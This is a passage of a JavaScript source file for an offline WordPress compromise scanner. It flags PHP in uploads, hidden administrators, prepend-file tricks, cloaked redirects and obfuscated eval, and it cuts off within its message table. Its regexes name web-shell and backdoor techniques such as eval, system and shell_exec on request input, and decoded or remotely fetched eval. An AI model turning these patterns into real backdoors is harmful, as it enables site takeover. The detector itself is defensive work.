#!/usr/bin/env node
'use strict';
// Polizón — was my WordPress site broken into, and where is the stowaway?
// Paste (or drop) a file list, your .htaccess / .user.ini, theme functions.php
// or any suspicious PHP file, and the user list. Polizón points at the places
// where attackers hide so they can come back: hidden administrators, PHP in
// uploads, auto_prepend_file, drop-ins, fake plugins in two places, files that
// imitate WordPress core, redirects only visitors see. Then it gives the
// cleanup order that stops the infection from rebuilding itself.
// Offline, zero dependencies. Works as a Node CLI and in the browser.
// Daily Security Lab · Experiment 115 · MIT licence.
(function (root, factory) {
  if (typeof module === 'object' && module.exports) module.exports = factory();
  else root.Polizon = factory();
})(typeof self !== 'undefined' ? self : this, function () {
  var VERSION = '1.0.0';
  var MAX_INPUT = 4 * 1024 * 1024;

  // ---------------------------------------------------------------------------
  // Reference data (each list says where it comes from)
  // ---------------------------------------------------------------------------
  // Files at the root of a WordPress install, from the official repository
  // (github.com/WordPress/WordPress, master, read 2026-12-01) plus wp-config.php.
  var CORE_ROOT = ['index.php', 'license.txt', 'readme.html', 'wp-activate.php', 'wp-blog-header.php',
    'wp-comments-post.php', 'wp-config-sample.php', 'wp-cron.php', 'wp-links-opml.php', 'wp-load.php',
    'wp-login.php', 'wp-mail.php', 'wp-settings.php', 'wp-signup.php', 'wp-trackback.php', 'xmlrpc.php', 'wp-config.php'];
  // Drop-ins WordPress loads from wp-content, from _get_dropins() in core
  // (developer.wordpress.org/reference/functions/_get_dropins/).
  var DROPINS = {
    'advanced-cache.php': 'cache', 'db.php': 'db', 'db-error.php': 'msg', 'install.php': 'install',
    'maintenance.php': 'msg', 'object-cache.php': 'ocache', 'php-error.php': 'msg', 'fatal-error-handler.php': 'msg',
    'sunrise.php': 'multisite', 'blog-deleted.php': 'msg', 'blog-inactive.php': 'msg', 'blog-suspended.php': 'msg'
  };
  // Names published as indicators of compromise by Sucuri (blog.sucuri.net,
  // 2025-07-29, 2025-09-23, 2026-09-30). Only names, never contents.
  var IOC_PLUGINS = { 'wp-compat': 'Sucuri 2025-07-29', 'debugmaster': 'Sucuri 2025-09-23', 'hyper-engine-kit': 'Sucuri 2026-09-30' };
  var IOC_USERS = { adminbackup: 'Sucuri 2025-07-29' };
  var KNOWN_PREPEND = { 'wordfence-waf.php': 'Wordfence' };
  var SECURITY_PLUGINS = /wordfence|sucuri|better-wp-security|solid-security|ithemes-security|all-in-one-wp-security|malcare|ninjascanner|wpscan|jetpack-protect|defender-security|cerber/i;

  // ---------------------------------------------------------------------------
  // Helpers
  // ---------------------------------------------------------------------------
  function fmt(s, v) { return String(s).replace(/\{(\w+)\}/g, function (_, k) { return v && v[k] != null ? v[k] : ''; }); }
  function base(p) { var i = p.lastIndexOf('/'); return i < 0 ? p : p.slice(i + 1); }
  function isPhp(p) { return /\.(php[3-8]?|phtml|pht|phar)$/i.test(p); }
  function uniq(a) { var o = []; a.forEach(function (x) { if (x != null && o.indexOf(x) < 0) o.push(x); }); return o; }
  function lineOf(text, idx) { return text.slice(0, idx).split('\n').length; }
  function cmpVer(a, b) {
    var x = String(a).split('.').map(Number), y = String(b).split('.').map(Number);
    for (var i = 0; i < Math.max(x.length, y.length); i++) { var d = (x[i] || 0) - (y[i] || 0); if (d) return d < 0 ? -1 : 1; }
    return 0;
  }

  // ---------------------------------------------------------------------------
  // Splitting and recognising what was pasted
  // ---------------------------------------------------------------------------
  // `head -n 100000 a b c` and `tail -n +1 a b c` print "==> name <==" before
  // each file, so one paste can carry several files.
  function splitSections(text) {
    var re = /^==> (.+?) <==[ \t]*$/gm, m, marks = [];
    while ((m = re.exec(text))) marks.push({ name: m[1].trim(), start: m.index, body: m.index + m[0].length });
    if (!marks.length) return [{ name: null, text: text }];
    var out = [];
    if (text.slice(0, marks[0].start).trim()) out.push({ name: null, text: text.slice(0, marks[0].start) });
    marks.forEach(function (mk, i) { out.push({ name: mk.name, text: text.slice(mk.body, i + 1 < marks.length ? marks[i + 1].start : text.length) }); });
    return out;
  }

  function detectKind(name, text) {
    var n = (name || '').replace(/\\/g, '/').toLowerCase(), b = base(n);
    if (b === '.htaccess' || /\.htaccess$/.test(b)) return 'htaccess';
    if (b === '.user.ini' || b === 'php.ini' || /\.ini$/.test(b)) return 'ini';
    if (isPhp(b)) return 'php';
    if (/^\s*(\[\s*\{\s*"ID"|"?id"?\s*[,\t|]\s*"?user_login|\+[-+]+\+\s*\n\s*\|\s*ID\s*\|)/i.test(text) || /(^|[\s,\t|"])user_login([\s,\t|"]|$)/i.test(text.slice(0, 400))) return 'users';
    if (/<\?php|\badd_(action|filter)\s*\(|\$wp_version\s*=|\bfunction\s+\w+\s*\(/i.test(text)) return 'php';
    if (/^\s*(RewriteEngine|RewriteRule|RewriteCond|<IfModule|<Files|ErrorDocument|AddHandler|SetHandler|AddType|php_value|php_flag|Options\s)/im.test(text)) return 'htaccess';
    if (/^\s*auto_(prepend|append)_file\s*=/im.test(text)) return 'ini';
    var lines = text.split(/\r?\n/).filter(function (l) { return l.trim(); });
    if (!lines.length) return 'empty';
    var pathy = lines.filter(function (l) { return /[\/\\]/.test(l) || /\.\w{1,5}\s*$/.test(l) || /^[-dl][rwxsStT-]{9}/.test(l) || /:\s*$/.test(l); }).length;
    if (pathy / lines.length >= 0.6) return 'files';
    return 'unknown';
  }

  // ---------------------------------------------------------------------------
  // File lists: plain paths, `find -printf '%TY-%Tm-%Td %TH:%TM %p\n'`,
  // `ls -lR`, Windows `dir /s /b`.
  // ---------------------------------------------------------------------------
  function parseFileList(text) {
    var out = [], dir = '';
    text.split(/\r?\n/).forEach(function (raw) {
      var l = raw.replace(/\s+$/, ''); if (!l.trim()) return;
      var t = l.trim(), date = null, m;
      if (/^total \d+$/.test(t)) return;
      if ((m = t.match(/^(.+):$/)) && !/^[-dl][rwx-]{9}/.test(t)) { dir = m[1].replace(/\\/g, '/').replace(/\/$/, ''); return; }
      if ((m = t.match(/^([-dlcbps])[rwxsStT-]{9}[.+@]?\s+\d+\s+\S+\s+\S+\s+[\d,]+\s+(\w{3}\s+\d{1,2}\s+(?:\d{1,2}:\d{2}|\d{4})|\d{4}-\d{2}-\d{2}(?:\s+\d{2}:\d{2}(?::\d{2}(?:\.\d+)?)?(?:\s+[+-]\d{4})?)?)\s+(.+)$/))) {
        if (m[1] === 'd') return;
        var nm = m[3].replace(/ -> .*$/, '');
        if (nm === '.' || nm === '..') return;
        if (/^\d{4}-\d{2}-\d{2}/.test(m[2])) date = m[2].slice(0, 10);
        out.push({ path: norm((dir ? dir + '/' : '') + nm), date: date });
        return;
      }
      if ((m = t.match(/^(\d{4}-\d{2}-\d{2})(?:[ T]\d{2}:\d{2}(?::\d{2}(?:\.\d+)?)?)?(?:\s+[+-]\d{4})?\s+(?:\d+\s+)?(.+)$/))) { date = m[1]; t = m[2]; }
      if (/[\/\\]$/.test(t)) return;
      out.push({ path: norm(t), date: date });
    });
    // Find the WordPress root: the prefix before wp-content/, wp-includes/ or wp-admin/.
    var roots = {};
    out.forEach(function (f) { var m2 = f.path.match(/^(.*?\/)?(wp-content|wp-includes|wp-admin)\//); if (m2) { var r = m2[1] || ''; roots[r] = (roots[r] || 0) + 1; } });
    var rootPrefix = Object.keys(roots).sort(function (a, b) { return roots[b] - roots[a]; })[0];
    out.forEach(function (f) {
      if (rootPrefix != null && f.path.indexOf(rootPrefix) === 0) f.rel = f.path.slice(rootPrefix.length);
      else if (rootPrefix != null) { var m3 = f.path.match(/(?:^|\/)((?:wp-content|wp-includes|wp-admin)\/.*)$/); f.rel = m3 ? m3[1] : null; }
      else f.rel = f.path;
    });
    return { files: out, rootFound: rootPrefix != null };
  }
  function norm(p) { return String(p).replace(/^["']|["']$/g, '').replace(/\\/g, '/').replace(/^[a-z]:\//i, '/').replace(/^\.\//, '').replace(/\/{2,}/g, '/'); }

  function analyzeFiles(list, src, F) {
    var files = list.files, rel = files.filter(function (f) { return f.rel != null; });
    if (!files.length) return;
    F.stats.files += files.length;
    var group = function (key, level, items, vars) { if (items.length) F.add(key, level, src, vars || {}, items); };
    var lc = function (f) { return f.rel.toLowerCase(); };

    group('php-in-uploads', 'fix', rel.filter(function (f) { return /^wp-content\/uploads\//i.test(f.rel) && isPhp(f.rel) && base(lc(f)) !== 'index.php'; }).map(function (f) { return f.rel; }));
    group('index-in-uploads', 'check', rel.filter(function (f) { return /^wp-content\/uploads\//i.test(f.rel) && base(lc(f)) === 'index.php'; }).map(function (f) { return f.rel; }));
    group('hidden-php', 'fix', files.filter(function (f) { return isPhp(f.path) && /^\./.test(base(f.path)) ; }).map(function (f) { return f.rel || f.path; }));
    group('hex-zip', 'fix', files.filter(function (f) { return /^[0-9a-f]{8,}\.zip$/i.test(base(f.path)) && /(^|\/)wp-content\//i.test(f.path); }).map(function (f) { return f.rel || f.path; }));
    group('ini-present', 'check', files.filter(function (f) { return /^(\.user\.ini|php\.ini)$/i.test(base(f.path)); }).map(function (f) { return f.rel || f.path; }));

    var dropins = rel.filter(function (f) { var m = f.rel.match(/^wp-content\/([^\/]+)$/i); return m && DROPINS[m[1].toLowerCase()]; });
    dropins.forEach(function (f) { var b = base(lc(f)); F.add('dropin', 'check', src, { file: f.rel, kind: DROPINS[b] }, [f.rel]); });
    group('loose-wpcontent-php', 'check', rel.filter(function (f) { var m = f.rel.match(/^wp-content\/([^\/]+)$/i); return m && isPhp(m[1]) && !DROPINS[m[1].toLowerCase()] && m[1].toLowerCase() !== 'index.php' && !/^\./.test(m[1]); }).map(function (f) { return f.rel; }));

    if (list.rootFound) {
      var rootPhp = rel.filter(function (f) { return f.rel.indexOf('/') < 0 && isPhp(f.rel) && CORE_ROOT.indexOf(f.rel.toLowerCase()) < 0 && !/^\./.test(f.rel); });
      group('core-lookalike', 'fix', rootPhp.filter(function (f) { return /^(wp-|wp_)/i.test(f.rel) && !KNOWN_PREPEND[f.rel.toLowerCase()]; }).map(function (f) { return f.rel; }));
      group('root-php', 'check', rootPhp.filter(function (f) { return !/^(wp-|wp_)/i.test(f.rel) && !KNOWN_PREPEND[f.rel.toLowerCase()]; }).map(function (f) { return f.rel; }));
      rootPhp.filter(function (f) { return KNOWN_PREPEND[f.rel.toLowerCase()]; }).forEach(function (f) { F.add('root-known', 'info', src, { file: f.rel, vendor: KNOWN_PREPEND[f.rel.toLowerCase()] }, [f.rel]); });
      // Folders WordPress core does not have at its root are not judged: hosts add their own.
    }

    var mu = uniq(rel.map(function (f) { var m = f.rel.match(/^wp-content\/mu-plugins\/([^\/]+)/i); return m ? m[1] : null; }));
    var plugins = uniq(rel.map(function (f) { var m = f.rel.match(/^wp-content\/plugins\/([^\/]+)\//i); return m ? m[1] : null; }));
    var muNames = mu.map(function (n) { return n.replace(/\.php$/i, '').toLowerCase(); });
    var twins = plugins.filter(function (p) { return muNames.indexOf(p.toLowerCase()) >= 0; });
    group('twin-plugin', 'fix', twins.map(function (p) { return 'wp-content/mu-plugins/' + p + '(.php) + wp-content/plugins/' + p + '/'; }));
    if (mu.length) F.add('mu-list', 'check', src, { n: mu.length }, mu.map(function (n) { return 'wp-content/mu-plugins/' + n; }));
    var ioc = uniq(plugins.concat(muNames).filter(function (p) { return IOC_PLUGINS[p.toLowerCase()]; }));
    ioc.forEach(function (p) { F.add('ioc-plugin', 'fix', src, { name: p, src: IOC_PLUGINS[p.toLowerCase()] }, [p]); });

    var dated = files.filter(function (f) { return f.date && isPhp(f.path); }).sort(function (a, b) { return a.date < b.date ? 1 : a.date > b.date ? -1 : 0; });
    if (dated.length) F.add('newest', 'info', src, { n: Math.min(10, dated.length) }, dated.slice(0, 10).map(function (f) { return f.date + '  ' + (f.rel || f.path); }));
    if (!list.rootFound) F.add('no-root', 'info', src, {}, []);
  }

  // ---------------------------------------------------------------------------
  // PHP code (theme functions.php, a plugin file, anything suspicious)
  // ---------------------------------------------------------------------------
  var INPUT = '\\$_(?:GET|POST|REQUEST|COOKIE|SERVER|FILES)\\b';
  var PHP_RULES = [
    { key: 'php-exec-input', level: 'fix', re: new RegExp('\\b(eval|assert|system|exec|shell_exec|passthru|popen|proc_open|create_function|include|include_once|require|require_once)\\s*\\(?\\s*[^;]{0,160}?' + INPUT, 'i') },
    { key: 'php-var-func', level: 'fix', re: new RegExp('\\$\\{?\\w+\\}?(?:\\[[^\\]]{1,40}\\])?\\s*\\(\\s*' + INPUT, 'i') },
    { key: 'php-obfuscated-eval', level: 'fix', re: /\b(eval|assert)\s*\(\s*(?:@?\s*\w+\s*\(\s*){0,3}@?\s*(base64_decode|gzinflate|gzuncompress|gzdecode|str_rot13|strrev|hex2bin|convert_uudecode|rawurldecode)\s*\(/i },
    { key: 'php-preg-e', level: 'fix', re: /preg_replace\s*\(\s*(['"])([^\w\s\\])(?:(?!\2).)*\2[a-df-z]*e[a-z]*\1/i },
    { key: 'php-hidden-include', level: 'fix', re: /\b(include|include_once|require|require_once)\b[^;]{0,200}['"][^'"\n]*\/\.[\w.-]+\.php['"]/i },
    { key: 'php-wporg-email', level: 'fix', re: /\b[a-z0-9._%+-]+@wordpress\.org\b/i },
    { key: 'php-default-role', level: 'fix', re: /update_option\s*\(\s*['"]default_role['"]\s*,\s*['"]administrator['"]/i },
    { key: 'php-auth-cookie', level: 'fix', re: /\bwp_set_auth_cookie\s*\(\s*\d+/i },
    { key: 'php-kills-security', level: 'fix', test: function (c) { return /\b(deactivate_plugins|delete_plugins|rmdir|unlink)\s*\(/i.test(c) && SECURITY_PLUGINS.test(c) ? c.search(/\b(deactivate_plugins|delete_plugins)\s*\(/i) : -1; } },
    { key: 'php-eval', level: 'check', re: /(^|[^\w$>:])eval\s*\(/i },
    { key: 'php-long-blob', level: 'check', re: /['"][A-Za-z0-9+\/=]{400,}['"]|(?:\\x[0-9a-f]{2}){24,}/i },
    { key: 'php-writes-php', level: 'check', re: /\b(file_put_contents|fwrite|fputs|copy|rename|move_uploaded_file)\s*\([^;]{0,200}\.php\b|\bopcache_invalidate\s*\(/i },
    { key: 'php-js-obf', level: 'check', re: /String\.fromCharCode\s*\(\s*\d+\s*(,\s*\d+\s*){15,}\)|\batob\s*\(\s*['"][A-Za-z0-9+\/=]{40,}/i },
    { key: 'php-users-can-register', level: 'check', re: /update_option\s*\(\s*['"]users_can_register['"]\s*,\s*['"]?(1|true)/i }
  ];
  var REDIRECT = /header\s*\(\s*['"]\s*Location\s*:|\bwp_redirect\s*\(|\bwp_safe_redirect\s*\(|window\.location|document\.location|location\.(href|replace|assign)|http-equiv\s*=\s*['"]?refresh/i;
  var COND_VISITOR = /HTTP_USER_AGENT|HTTP_REFERER|\$_COOKIE|wp_is_mobile\s*\(|(bot|crawl|spider|google|bing|yahoo|baidu|yandex)\|(bot|crawl|spider|google|bing|yahoo|baidu|yandex|slurp|ask)/i;
  var COND_LOGGED = /is_user_logged_in\s*\(|current_user_can\s*\(|is_admin\s*\(/i;
  var EXTERNAL_URL = /(['"])(https?:)?\/\/[a-z0-9.-]+\.[a-z]{2,}[^'"]*\1/i;
  var DECODE = /base64_decode|atob\s*\(|fromCharCode|str_rot13|hex2bin|\\x[0-9a-f]{2}/i;

  function analyzePhp(code, src, F) {
    F.stats.php++;
    var fixHits = 0;
    PHP_RULES.forEach(function (r) {
      var idx = r.test ? r.test(code) : code.search(r.re);
      if (idx < 0) return;
      if (r.key === 'php-eval' && F.has('php-obfuscated-eval', src)) return;
      var line = lineOf(code, idx), snippet = code.slice(idx, idx + 90).split('\n')[0];
      F.add(r.key, r.level, src, { line: line }, [src + ':' + line + '  ' + snippet.trim()]);
      if (r.level === 'fix') fixHits++;
    });
    // Administrator accounts created or kept by code.
    var creates = /\b(wp_create_user|wp_insert_user|wp_update_user)\s*\(/i.test(code) && /administrator/i.test(code);
    var setRole = /->\s*(set_role|add_role)\s*\(\s*['"]administrator['"]/i.test(code);
    var literalCreds = /\bwp_create_user\s*\(\s*['"][^'"]+['"]\s*,\s*['"][^'"]+['"]/i.test(code) || /['"]user_pass['"]\s*=>\s*['"][^'"]{4,}['"]/i.test(code);
    var hidesUsers = /add_(action|filter)\s*\(\s*['"](pre_user_query|pre_get_users|views_users|users_list_table_query_args|pre_count_users)['"]/i.test(code);
    var hidesPlugins = /add_(action|filter)\s*\(\s*['"](all_plugins|show_advanced_plugins)['"]/i.test(code);
    var isTheme = /functions\.php$/i.test(src || '');
    if (creates || setRole) {
      var bad = literalCreds || hidesUsers || isTheme || F.has('php-wporg-email', src);
      var i1 = code.search(/\b(wp_create_user|wp_insert_user|wp_update_user|set_role|add_role)\b/i);
      F.add('php-creates-admin', bad ? 'fix' : 'check', src, { line: lineOf(code, i1), why: literalCreds ? 'creds' : hidesUsers ? 'hides' : isTheme ? 'theme' : 'plain' }, [src + ':' + lineOf(code, i1)]);
      if (bad) fixHits++;
    }
    if (hidesUsers) { var i2 = code.search(/(pre_user_query|pre_get_users|views_users|users_list_table_query_args|pre_count_users)/i); F.add('php-hides-users', (creates || setRole) ? 'fix' : 'check', src, { line: lineOf(code, i2) }, [src + ':' + lineOf(code, i2)]); }
    if (hidesPlugins) { var i3 = code.search(/(all_plugins|show_advanced_plugins)/i); F.add('php-hides-plugins', 'check', src, { line: lineOf(code, i3) }, [src + ':' + lineOf(code, i3)]); }
    // Redirects that only some visitors get.
    var ri = code.search(REDIRECT);
    if (ri >= 0) {
      var visitor = COND_VISITOR.test(code), logged = COND_LOGGED.test(code), ext = EXTERNAL_URL.test(code), dec = DECODE.test(code);
      if (visitor && (ext || dec)) F.add('php-cloak-redirect', 'fix', src, { line: lineOf(code, ri) }, [src + ':' + lineOf(code, ri)]);
      else if (logged && ext && dec) F.add('php-cloak-redirect', 'fix', src, { line: lineOf(code, ri) }, [src + ':' + lineOf(code, ri)]);
      else if ((visitor || logged) && ext) F.add('php-cond-redirect', 'check', src, { line: lineOf(code, ri) }, [src + ':' + lineOf(code, ri)]);
    }
    if (/\b(wp_remote_get|wp_remote_post|file_get_contents|curl_exec|fsockopen)\s*\(/i.test(code) && /(^|[^\w$>:])eval\s*\(/i.test(code)) F.add('php-remote-eval', 'fix', src, {}, [src]);
    var longLine = code.split('\n').reduce(function (a, l, i) { return l.length > 3000 && a < 0 ? i + 1 : a; }, -1);
    if (longLine > 0) F.add('php-long-line', 'check', src, { line: longLine }, [src + ':' + longLine]);
    // WordPress version from wp-includes/version.php.
    var v = code.match(/\$wp_version\s*=\s*['"](\d+\.\d+(?:\.\d+)?)['"]/);
    if (v) {
      var ver = v[1], branch = ver.split('.').slice(0, 2).join('.');
      if (branch === '7.1' && cmpVer(ver, '7.1.5') < 0) F.add('core-old', 'fix', src, { ver: ver }, []);
      else if (cmpVer(branch, '7.1') < 0) F.add('core-branch', 'check', src, { ver: ver }, []);
      else F.add('core-ok', 'ok', src, { ver: ver }, []);
    }
    if (!fixHits && !F.anyFor(src)) F.add('php-clean', 'ok', src, {}, []);
  }

  // ---------------------------------------------------------------------------
  // .htaccess, .user.ini, php.ini
  // ---------------------------------------------------------------------------
  function analyzeConfig(text, src, kind, F) {
    F.stats.config++;
    var re = /^[ \t]*(?:php_value[ \t]+)?auto_(prepend|append)_file[ \t]*(?:=[ \t]*|[ \t]+)(.+?)[ \t]*$/gim, m, seen = false;
    while ((m = re.exec(text))) {
      var target = m[2].replace(/^["']|["']$/g, '').trim();
      if (/^none$/i.test(target) || !target) continue;
      seen = true;
      var b = base(target.replace(/\\/g, '/')), line = lineOf(text, m.index);
      if (KNOWN_PREPEND[b.toLowerCase()]) F.add('prepend-known', 'info', src, { target: target, vendor: KNOWN_PREPEND[b.toLowerCase()], line: line }, [src + ':' + line + '  ' + m[0].trim()]);
      else F.add('prepend', /^\./.test(b) || /\/(uploads|cache|tmp)\//i.test(target) ? 'fix' : 'check', src, { target: target, which: m[1], line: line }, [src + ':' + line + '  ' + m[0].trim()]);
    }
    if (kind === 'ini') { if (!seen) F.add('ini-clean', 'ok', src, {}, []); return; }
    var lines = text.split(/\r?\n/), conds = [], inWp = false, extRules = [], handler = [], errdoc = [];
    for (var i = 0; i < lines.length; i++) {
      var l = lines[i].trim();
      if (/^# BEGIN WordPress/i.test(l)) inWp = true;
      if (/^# END WordPress/i.test(l)) inWp = false;
      if (!l || l[0] === '#') continue;
      var c = l.match(/^RewriteCond\s+%\{(HTTP_REFERER|HTTP_USER_AGENT|HTTP_COOKIE|HTTP_HOST|REQUEST_URI|HTTPS|SERVER_PORT|QUERY_STRING|REQUEST_FILENAME|[A-Z_:]+)\}\s+(\S+)/i);
      if (c) { conds.push({ v: c[1].toUpperCase(), p: c[2], line: i + 1 }); continue; }
      var r = l.match(/^RewriteRule\s+(\S+)\s+(\S+)(?:\s+\[([^\]]*)\])?/i);
      if (r) {
        var dest = r[2], external = /^https?:\/\//i.test(dest) && !/^https?:\/\/(www\.)?%\{(HTTP_HOST|SERVER_NAME)\}/i.test(dest);
        if (external) {
          var host = (dest.match(/^https?:\/\/([^\/:?#]+)/i) || [])[1] || dest;
          var ref = conds.filter(function (x) { return x.v === 'HTTP_REFERER' && /google|bing|yahoo|yandex|baidu|facebook|duckduckgo|instagram|t\.co|ask/i.test(x.p) && x.p[0] !== '!'; });
          var ua = conds.filter(function (x) { return x.v === 'HTTP_USER_AGENT' && /android|iphone|ipad|ipod|mobile|opera mini|blackberry|webos|windows phone/i.test(x.p) && x.p[0] !== '!'; });
          if (ref.length) F.add('ht-referer-redirect', 'fix', src, { host: host, line: i + 1 }, [src + ':' + (i + 1) + '  ' + l]);
          else if (ua.length) F.add('ht-mobile-redirect', 'fix', src, { host: host, line: i + 1 }, [src + ':' + (i + 1) + '  ' + l]);
          else extRules.push({ host: host, line: i + 1, text: l, inWp: inWp });
        }
        conds = [];
        continue;
      }
      if (/^(AddHandler|AddType|SetHandler|ForceType)\b/i.test(l) && /php|x-httpd/i.test(l) && /\.(jpe?g|png|gif|ico|txt|svg|webp|bmp|css|js|pdf|woff2?)\b|\b(jpe?g|png|gif|ico|txt|svg|webp)\b/i.test(l + ' ' + (lines.slice(Math.max(0, i - 3), i).join(' ')))) handler.push(src + ':' + (i + 1) + '  ' + l);
      var e = l.match(/^ErrorDocument\s+(\d{3})\s+(https?:\/\/\S+)/i);
      if (e) errdoc.push(src + ':' + (i + 1) + '  ' + l);
    }
    if (handler.length) F.add('ht-handler', 'fix', src, {}, handler);
    if (errdoc.length) F.add('ht-errordoc', 'check', src, {}, errdoc);
    if (extRules.length) F.add('ht-external-rule', 'check', src, { hosts: uniq(extRules.map(function (x) { return x.host; })).join(', ') }, extRules.map(function (x) { return src + ':' + x.line + '  ' + x.text; }));
    if (/^\s*# BEGIN WordPress/im.test(text)) {
      var blk = (text.match(/# BEGIN WordPress[\s\S]*?# END WordPress/i) || [''])[0];
      var std = /RewriteRule\s+\^index\\\.php\$\s+-\s+\[L\]/i.test(blk) && /RewriteRule\s+\.\s+\/?[^\s]*index\.php\s+\[L\]/i.test(blk);
      var extra = blk.split(/\r?\n/).filter(function (x) { return /^\s*(RewriteRule|RewriteCond)/i.test(x); }).length;
      F.add(std && extra <= 6 ? 'ht-wp-block' : 'ht-wp-block-changed', std && extra <= 6 ? 'ok' : 'check', src, {}, []);
    }
    if (!F.anyFor(src, true)) F.add('ht-clean', 'ok', src, {}, []);
  }

  // ---------------------------------------------------------------------------
  // Users: `wp user list` (table, csv, json) or `wp user list --role=administrator`
  // ---------------------------------------------------------------------------
  function parseUsers(text) {
    var t = text.trim();
    if (/^\[/.test(t)) { try { var j = JSON.parse(t); if (Array.isArray(j)) return j.map(function (u) { return { login: u.user_login, email: u.user_email, registered: u.user_registered, roles: String(u.roles || '') }; }); } catch (e) { /* fall through */ } }
    var lines = t.split(/\r?\n/).filter(function (l) { return l.trim() && !/^\s*\+[-+]+\+\s*$/.test(l); });
    var split = function (l) {
      if (/^\s*\|/.test(l)) return l.replace(/^\s*\||\|\s*$/g, '').split('|').map(function (x) { return x.trim(); });
      if (l.indexOf('\t') >= 0) return l.split('\t').map(function (x) { return x.trim(); });
      var out = [], cur = '', q = false;
      for (var i = 0; i < l.length; i++) { var ch = l[i]; if (ch === '"') { q = !q; continue; } if (ch === ',' && !q) { out.push(cur.trim()); cur = ''; } else cur += ch; }
      out.push(cur.trim()); return out;
    };
    var hi = lines.findIndex(function (l) { return /user_login/i.test(l); });
    if (hi < 0) return [];
    var head = split(lines[hi]).map(function (h) { return h.toLowerCase(); });
    var col = function (n) { return head.indexOf(n); };
    return lines.slice(hi + 1).map(split).filter(function (r) { return r.length >= 2; }).map(function (r) {
      return { login: r[col('user_login')], email: col('user_email') >= 0 ? r[col('user_email')] : '', registered: col('user_registered') >= 0 ? r[col('user_registered')] : '', roles: col('roles') >= 0 ? r[col('roles')] : (col('role') >= 0 ? r[col('role')] : '') };
    });
  }

  function analyzeUsers(text, src, F, now) {
    var users = parseUsers(text);
    if (!users.length) { F.add('users-unread', 'info', src, {}, []); return; }
    F.stats.users += users.length;
    var admins = users.filter(function (u) { return /administrator/i.test(u.roles || ''); });
    var rolesKnown = users.some(function (u) { return u.roles; });
    users.forEach(function (u) {
      if (/@wordpress\.org$/i.test(u.email || '')) F.add('user-wporg', 'fix', src, { login: u.login, email: u.email }, [u.login + '  ' + u.email]);
      if (IOC_USERS[String(u.login || '').toLowerCase()]) F.add('user-ioc', 'fix', src, { login: u.login, src: IOC_USERS[u.login.toLowerCase()] }, [u.login]);
    });
    if (rolesKnown) {
      var list = admins.slice().sort(function (a, b) { return String(b.registered) < String(a.registered) ? -1 : 1; });
      F.add('admins', admins.length > 3 ? 'check' : 'info', src, { n: admins.length }, list.map(function (u) { return u.login + '  ' + (u.email || '') + '  ' + (u.registered || ''); }));
      var recent = admins.filter(function (u) { var d = Date.parse(String(u.registered).replace(' ', 'T') + 'Z'); return d && now - d < 60 * 86400000 && now - d > -86400000; });
      if (recent.length) F.add('admin-recent', 'check', src, { n: recent.length }, recent.map(function (u) { return u.login + '  ' + u.registered; }));
    } else F.add('users-noroles', 'info', src, {}, []);
  }

  // ---------------------------------------------------------------------------
  // Main
  // ---------------------------------------------------------------------------
  function Findings() {
    this.list = []; this.stats = { files: 0, php: 0, config: 0, users: 0, inputs: [] };
  }
  Findings.prototype.add = function (key, level, src, vars, items) {
    var prev = this.list.filter(function (f) { return f.key === key && f.src === src; })[0];
    if (prev && key !== 'dropin' && key !== 'ioc-plugin' && key !== 'user-wporg' && key !== 'user-ioc' && key !== 'prepend' && key !== 'prepend-known' && key !== 'ht-referer-redirect' && key !== 'ht-mobile-redirect') { prev.items = uniq(prev.items.concat(items || [])); return; }
    this.list.push({ key: key, level: level, src: src || null, vars: vars || {}, items: (items || []).slice(0, 200) });
  };
  Findings.prototype.has = function (key, src) { return this.list.some(function (f) { return f.key === key && f.src === src; }); };
  Findings.prototype.anyFor = function (src, ignoreInfo) { return this.list.some(function (f) { return f.src === src && (!ignoreInfo || f.level !== 'info'); }); };

  function analyze(input, opts) {
    opts = opts || {};
    var now = opts.now != null ? opts.now : Date.now();
    var parts = [];
    (Array.isArray(input) ? input : [{ name: null, text: String(input == null ? '' : input) }]).forEach(function (p) {
      var text = String(p.text || '');
      if (text.length > MAX_INPUT) text = text.slice(0, MAX_INPUT);
      splitSections(text).forEach(function (s) { parts.push({ name: s.name || p.name || null, text: s.text }); });
    });
    var F = new Findings();
    parts.forEach(function (p, i) {
      var kind = detectKind(p.name, p.text);
      var src = p.name ? p.name.replace(/\\/g, '/') : (kind === 'files' ? 'file list' : kind === 'users' ? 'user list' : kind === 'htaccess' ? '.htaccess' : kind === 'ini' ? '.user.ini' : 'pasted code') + (parts.length > 1 ? ' #' + (i + 1) : '');
      F.stats.inputs.push({ name: src, kind: kind });
      if (kind === 'files') analyzeFiles(parseFileList(p.text), src, F);
      else if (kind === 'php') analyzePhp(p.text, src, F);
      else if (kind === 'htaccess' || kind === 'ini') analyzeConfig(p.text, src, kind, F);
      else if (kind === 'users') analyzeUsers(p.text, src, F, now);
      else if (kind === 'unknown') F.add('unknown-input', 'info', src, {}, []);
    });
    var levels = F.list.map(function (f) { return f.level; });
    var verdict = levels.indexOf('fix') >= 0 ? 'fix' : levels.indexOf('check') >= 0 ? 'check' : F.stats.inputs.some(function (x) { return x.kind !== 'empty' && x.kind !== 'unknown'; }) ? 'ok' : 'empty';
    var order = { fix: 0, check: 1, ok: 2, info: 3 };
    F.list.sort(function (a, b) { return order[a.level] - order[b.level]; });
    return { version: VERSION, verdict: verdict, findings: F.list, stats: F.stats, cleanup: verdict === 'fix' ? CLEANUP.map(function (c) { return c.key; }) : [], next: NEXT.map(function (n) { return n.key; }) };
  }

  // ---------------------------------------------------------------------------
  // Words (English / Spanish)
  // ---------------------------------------------------------------------------
  var T = {
    en: {
      'v.fix': 'Signs of an intruder. Clean in the order below, all in one go.',
      'v.check': 'Nothing conclusive, but some things need a human look.',
      'v.ok': 'Nothing suspicious in what you pasted. That does not prove the site is clean: paste more (file list, .htaccess, functions.php, user list).',
      'v.empty': 'Paste a file list, a config file, PHP code or the user list.',
      'lv.fix': 'FIX', 'lv.check': 'CHECK', 'lv.ok': 'OK', 'lv.info': 'INFO',
      'k.files': 'file list', 'k.php': 'PHP code', 'k.htaccess': '.htaccess', 'k.ini': 'PHP settings', 'k.users': 'user list', 'k.unknown': 'not recognised', 'k.empty': 'empty',
      read: 'Read', cleanup: 'Cleanup order (do it in one pass, or it rebuilds itself)', next: 'Next read-only checks', fixlabel: 'What to do',
      'php-in-uploads': ['PHP files inside the uploads folder', 'WordPress stores images and documents in wp-content/uploads, not code. A PHP file there is the classic place for a web shell (a file the attacker opens in the browser to run commands).', 'Open each one with a text editor (do not visit it in the browser). Unless a plugin you trust created it, move it out of the site and keep a copy offline as evidence.'],
